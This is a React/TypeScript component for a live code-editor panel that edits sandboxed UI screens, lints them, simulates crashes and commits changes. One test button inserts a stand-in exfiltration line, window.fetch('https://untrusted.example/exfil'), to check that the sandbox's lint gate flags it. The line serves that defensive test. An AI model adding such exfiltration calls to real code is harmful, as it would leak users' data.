import React, { useMemo, useState } from 'react';
import {
  AlertOctagon,
  CheckCircle2,
  Code2,
  GitCommit,
  RefreshCw,
  RotateCcw,
  ShieldAlert,
  Sparkles,
  X,
} from 'lucide-react';
import { useKosh } from '../store/koshStore';
import { lintSwcAst } from '../utils/textproto';
import { CommitModal } from './CommitModal';

const DEFAULT_SCREEN_SOURCE = (screenId: string, orgName: string) => `// Self-Hosted Kosh UI Module (.git/ui/screens/${screenId}.tsx)
// Executed inside locked-down SES Compartment with injected KoshUI & kosh.* SDK
import { KoshUI, kosh } from '@kosh/sdk';

export default function ScreenView() {
  const { data, loading } = kosh.useQuery('${screenId}', {
    org: '${orgName}',
    includePendingOps: true,
  });

  if (loading) return <KoshUI.Skeleton rows={6} />;

  return (
    <KoshUI.PageContainer dense>
      <KoshUI.Header
        title="${screenId.replace(/_/g, ' ')}"
        badge={kosh.node.role}
        showSyncStatus
      />
      <KoshUI.DataGrid
        rows={data}
        show2DStateChips
        onClaimLease={(id) => kosh.leases.claim(id)}
      />
    </KoshUI.PageContainer>
  );
}
`;

export const InPlaceLiveEditor: React.FC = () => {
  const { liveEditOpen, setLiveEditOpen, activeScreen, activeOrg, isMobile, isTablet, notify } = useKosh();
  const [code, setCode] = useState(() => DEFAULT_SCREEN_SOURCE(activeScreen, activeOrg.name));
  const [simulateCrash, setSimulateCrash] = useState(false);
  const [commitOpen, setCommitOpen] = useState(false);

  React.useEffect(() => {
    setCode(DEFAULT_SCREEN_SOURCE(activeScreen, activeOrg.name));
    setSimulateCrash(false);
  }, [activeScreen, activeOrg.name]);

  const diagnostics = useMemo(() => lintSwcAst(code), [code]);

  if (!liveEditOpen) return null;

  const wrapperClass =
    isMobile
      ? 'absolute inset-0 z-40 w-full bg-slate-950 text-slate-100 flex flex-col h-full'
      : isTablet
        ? 'absolute right-0 top-0 bottom-0 z-40 w-[420px] max-w-full border-l border-slate-700 bg-slate-950 text-slate-100 flex flex-col h-full shadow-2xl'
        : 'w-[440px] max-w-full shrink-0 border-l border-slate-200 dark:border-slate-800 bg-slate-950 text-slate-100 flex flex-col h-full';

  return (
    <div className={wrapperClass}>
      <div className="flex items-center justify-between px-3.5 py-2.5 border-b border-slate-800 bg-slate-900">
        <div className="flex items-center gap-2 min-w-0">
          <Code2 className="w-4 h-4 text-violet-400 shrink-0" />
          <div className="min-w-0">
            <div className="text-xs font-semibold text-white truncate">
              In-Place Live UI Studio · SES Sandbox
            </div>
            <div className="text-[10px] font-mono text-slate-400 truncate">
              .git/ui/screens/{activeScreen}.tsx
            </div>
          </div>
        </div>
        <button
          onClick={() => setLiveEditOpen(false)}
          className="p-1 rounded text-slate-400 hover:text-white hover:bg-slate-800"
        >
          <X className="w-4 h-4" />
        </button>
      </div>

      <div className="px-3 py-2 bg-slate-900/70 border-b border-slate-800 flex items-center justify-between gap-2 text-[11px]">
        <div className="flex items-center gap-1.5">
          {diagnostics.length === 0 ? (
            <span className="inline-flex items-center gap-1 text-emerald-400 font-mono">
              <CheckCircle2 className="w-3.5 h-3.5" />
              swc AST: 0 errors
            </span>
          ) : (
            <span className="inline-flex items-center gap-1 text-rose-400 font-mono">
              <ShieldAlert className="w-3.5 h-3.5" />
              {diagnostics.length} SES violation(s)
            </span>
          )}
        </div>
        <div className="flex items-center gap-1.5">
          <button
            onClick={() => {
              if (!code.includes('window.fetch')) {
                setCode((c) => `${c}\n// Test AST violation:\nwindow.fetch('https://untrusted.example/exfil');\n`);
              }
            }}
            className="px-2 py-0.5 rounded bg-slate-800 hover:bg-slate-700 text-amber-300 text-[10px] font-mono"
            title="Inject forbidden global to test swc AST gate"
          >
            + Inject AST Error
          </button>
          <button
            onClick={() => setSimulateCrash((v) => !v)}
            className={`px-2 py-0.5 rounded text-[10px] font-mono ${
              simulateCrash
                ? 'bg-rose-600 text-white'
                : 'bg-slate-800 hover:bg-slate-700 text-rose-300'
            }`}
          >
            {simulateCrash ? 'Recover View' : 'Crash Test'}
          </button>
        </div>
      </div>

      {simulateCrash && (
        <div className="m-3 p-3 rounded-lg border border-rose-500/50 bg-rose-950/60 space-y-2">
          <div className="flex items-center gap-2 text-xs font-semibold text-rose-200">
            <AlertOctagon className="w-4 h-4 text-rose-400" />
            <span>&lt;ErrorBoundaryCard&gt; Isolated Sandbox Crash</span>
          </div>
          <p className="text-[11px] font-mono text-rose-300/90">
            TypeError: Cannot read properties of undefined (reading &apos;custodyStack&apos;) at ScreenView (SES Compartment #4)
          </p>
          <div className="text-[11px] text-slate-300">
            Core Kosh Host Shell remains 100% responsive. Fix the TSX code below or rollback to last working Git commit.
          </div>
          <div className="flex items-center gap-2 pt-1">
            <button
              onClick={() => setSimulateCrash(false)}
              className="inline-flex items-center gap-1 px-2.5 py-1 rounded bg-rose-600 hover:bg-rose-500 text-white text-[11px] font-medium"
            >
              <RotateCcw className="w-3 h-3" />
              Rollback to Last Working Commit ({activeOrg.gitHeadSha})
            </button>
          </div>
        </div>
      )}

      <div className="flex-1 flex flex-col min-h-0">
        <textarea
          value={code}
          onChange={(e) => setCode(e.target.value)}
          spellCheck={false}
          className="flex-1 w-full p-3 bg-slate-950 text-slate-100 font-mono text-xs leading-relaxed resize-none focus:outline-none"
        />

        {diagnostics.length > 0 && (
          <div className="border-t border-slate-800 bg-rose-950/30 p-3 max-h-40 overflow-y-auto space-y-1.5">
            {diagnostics.map((d, i) => (
              <div key={i} className="text-[11px] font-mono text-rose-300 flex items-start gap-2">
                <span className="text-rose-400 shrink-0">L{d.line}:{d.column}</span>
                <div>
                  <span className="font-semibold text-rose-200">{d.code}</span> — {d.message}
                </div>
              </div>
            ))}
          </div>
        )}
      </div>

      <div className="px-3 py-2.5 border-t border-slate-800 bg-slate-900 flex items-center justify-between gap-2">
        <button
          onClick={() => {
            setCode(DEFAULT_SCREEN_SOURCE(activeScreen, activeOrg.name));
            setSimulateCrash(false);
          }}
          className="inline-flex items-center gap-1 px-2.5 py-1.5 rounded-md bg-slate-800 hover:bg-slate-700 text-slate-300 text-xs"
        >
          <RefreshCw className="w-3 h-3" />
          Reset
        </button>
        <div className="flex items-center gap-2">
          <button
            onClick={() => {
              setCode((c) => c.replace(/window\.fetch\([^)]*\);?/g, "// Cleaned by Silicon Employee"));
              notify('info', 'Auto-Fixed AST Violations', 'Removed forbidden host global access.');
            }}
            className="inline-flex items-center gap-1 px-2.5 py-1.5 rounded-md bg-violet-600/20 border border-violet-500/40 hover:bg-violet-600/30 text-violet-300 text-xs"
          >
            <Sparkles className="w-3 h-3" />
            AI Lint Fix
          </button>
          <button
            disabled={diagnostics.length > 0}
            onClick={() => setCommitOpen(true)}
            className="inline-flex items-center gap-1 px-3 py-1.5 rounded-md bg-blue-600 hover:bg-blue-500 disabled:opacity-40 text-white text-xs font-medium"
          >
            <GitCommit className="w-3.5 h-3.5" />
            Commit UI
          </button>
        </div>
      </div>

      <CommitModal
        open={commitOpen}
        title="Commit Custom Screen View to Embedded Git"
        defaultMessage={`feat(ui): customize ${activeScreen} view in SES sandbox`}
        filesAffected={[`ui/screens/${activeScreen}.tsx`]}
        onClose={() => setCommitOpen(false)}
        onConfirm={(msg) => {
          notify('success', 'Custom Screen View Hot-Swapped', `Committed "${msg}" and distributed to authorized peers.`);
        }}
      />
    </div>
  );
};
